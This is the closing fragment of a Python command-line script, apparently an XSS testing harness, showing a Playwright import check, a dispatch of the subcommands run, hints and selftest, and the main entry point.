            sys.exit("playwright not importable; run with the BBH venv (bbh skills/xss/scripts/enforcer_harness.py ...)")
    return {"run": cmd_run, "hints": cmd_hints, "selftest": cmd_selftest}[args.cmd](args)


if __name__ == "__main__":
    sys.exit(main())
